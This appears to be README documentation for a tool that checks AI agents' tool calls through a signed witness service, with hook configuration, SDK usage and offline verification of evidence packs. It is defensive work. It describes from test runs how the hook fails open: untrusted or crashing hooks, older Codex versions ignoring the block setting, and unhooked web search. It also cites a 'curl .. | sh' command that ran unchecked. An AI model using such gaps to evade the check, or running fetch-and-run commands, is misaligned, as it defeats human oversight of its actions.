The same hook speaks each agent's own language: `deus-witness-hook --agent codex|goose|openhands` (or `DEUS_WITNESS_AGENT`). A Witness
question is a block in these agents (they have no question of their own here): answer in Witness, then let the agent repeat the call.
`deus-witness-hook --doctor` warns about an agent that would let a call run when the hook fails.

**Codex: without trusting the hook in `/hooks` there is no protection.** Codex runs a hook you added yourself only after you review and
trust it in `/hooks`; a new or changed hook is skipped until you do, and the call then runs unchecked (our live run, Codex CLI 0.170,
19.11: with the hook not trusted, `curl .. | sh` ran). Codex's documentation also says a hook error, timeout or malformed answer can let the tool run (our run: a hook
that crashed with exit 1 let the call run). The Witness hook answers deny on its own errors and when the witness does not answer
(same run: blocked). In `~/.codex/config.toml`:
```toml
[[hooks.PreToolUse]]
matcher = ".*"
[[hooks.PreToolUse.hooks]]
type = "command"
command = "deus-witness-hook --agent codex"
onFailure = "block"

[[hooks.SessionStart]]
matcher = "startup|resume"
[[hooks.SessionStart.hooks]]
type = "command"
command = "deus-witness-hook --session-start --agent codex"
```
`onFailure = "block"` (exactly this spelling; `on_failure` is ignored) makes Codex 0.173 or newer refuse the call when the Witness
hook itself fails -- crashes, or is missing after a broken install (our live run 09.12, Codex 0.173 and 0.175: blocked; 0.172 and
older drop the key silently and run the call, so update Codex). In a `hooks.json` the same key goes into the hook object:
`{"type": "command", "command": "deus-witness-hook --agent codex", "onFailure": "block"}`.
Then open `/hooks` in Codex and trust both entries. The SessionStart entry reminds you at every start that only a trusted PreToolUse
hook protects the session (it cannot see whether Codex trusts that entry), and says so plainly when no PreToolUse hook names
deus-witness-hook. Hosted tools of Codex (web search) do not pass through hooks.

## SDK (no MCP)
```python
from deus_witness import Witness
w = Witness("https://witness.sipkigroup.com", "dwk_...")
r = w.act("send_email", {"to": "bob@acme.example", "subject": "hi", "body": "..."})
if r.verdict == "allow" and w.present(r.rid)["result"] == "accept":
    ...                      # do the thing
    w.report(r.rid, True)
```
0.2: `w.catalog(tools)` sends a tools/list (`[{name, description, inputSchema}]`) as `POST /v1/catalog`; `w.coverage()` runs the
light doctor here and sends `POST /v1/coverage` (or pass your own report: `w.coverage({"level": "C2", "unwitnessed": []})`).
`verify_aar(aar_bytes, witness_pub, expect_request)` is a standalone receipt check.

## Check an evidence pack offline (0.2.26)
```
deus-witness-verify-pack deus-witness-evidence-<account>-<time>.zip --offline     # or: python -m deus_witness.verify_pack <pack.zip> --offline
```
Last line `RESULT: VALID` (exit 0) or `RESULT: INVALID` (exit 1). The checker comes from this package, not from the pack, so a doctored pack cannot bring its own checker.
It verifies signatures (COSE / EdDSA / ES256 / WebAuthn), the hash chain, Merkle roots and inclusion, the key registry, team policy and quorum, the manifest and the anchors
(RFC 3161 tokens and the Bitcoin proof need `pip install "deus-witness[verify]"`; `--offline` skips the explorers).
**Post-quantum (honest status):** signatures are classical today (Ed25519 witness, ES256 passkeys); every 30 minutes the log is hash-anchored to Bitcoin via OpenTimestamps, so a receipt anchored in a Bitcoin block before a large quantum computer exists cannot be back-dated or forged later -- *when checked with* `--pq-cutoff=YYYY-MM-DD` (only entries under a Bitcoin block before that day count; a calendar's `pending` promise and RFC 3161 tokens do not; otherwise `RESULT: NOT PROVEN`, exit 3); traffic to the hosted witness already uses hybrid post-quantum TLS (X25519MLKEM768), the self-host kit's Caddy >= 2.10 too; a post-quantum server signature (ML-DSA) is in progress.
Since 0.2.52 it also replays every allow/deny/defer decision against the signed mandate (expiry, revocation, recipients, limits and budget, classes):
`decisions: N/N replayed ...`, and a verdict the rules do not give is `VERDICT_NOT_REPRODUCIBLE` (INVALID). The action fields themselves are the
witness's classification of the tool call (a `trust:` line); for `command` actions they come from the server's shell parser, which is not in this
package (`decisions: NOT_REPLAYABLE ...`). A shown object `views/<rid>.json` is hashed against the owner's signed presentation hash
(`VIEW_MISMATCH`); without it the line is `warning VIEW_UNVERIFIABLE`, INVALID with `--require-views` (0.2.54: for every signed approval, allowance and release, walked from the signed records; a repeated member name in a view file is `MALFORMED`). A folder with `bundle.cbor` + `vector.json`
is checked as a Mandate Receipt v0 conformance bundle (`RESULT: VALID | UNPROVEN <codes> | INVALID <code>`).
Since 0.2.53 it knows the purchase members `allowed_payees` (byte-exact payee list) and `min_per_action` (server 0.2.83); older checkers call such a mandate malformed.
Since 0.2.55 it reads `runs/<id>.cose`, the CI run context the witness signed (server 0.2.85+): it checks the witness signature, the ledger position and every linked decision, and prints whether the values were `VERIFIED` by the witness from a GitHub Actions OIDC token or `DECLARED` by the CI job, with repository, commit, run, workflow_ref, actor and how many decisions are linked. A member written by a later server is `warning RUN_CONTEXT_UNKNOWN_FIELD`, not INVALID.
Pass `--witness-kid=<hex>` with the key id you fetched yourself from `https://<service>/v1/witness`.
Full flags and output lines: `docs/verify.md`.

## Demo tools
`deus-witness-demo-tools` is a stdio MCP server with `send_email`, `purchase`, `delete_resource`, `publish`, `read_file`;
nothing real happens, each call appends a line to `$DEUS_DEMO_OUT/effects.jsonl`.
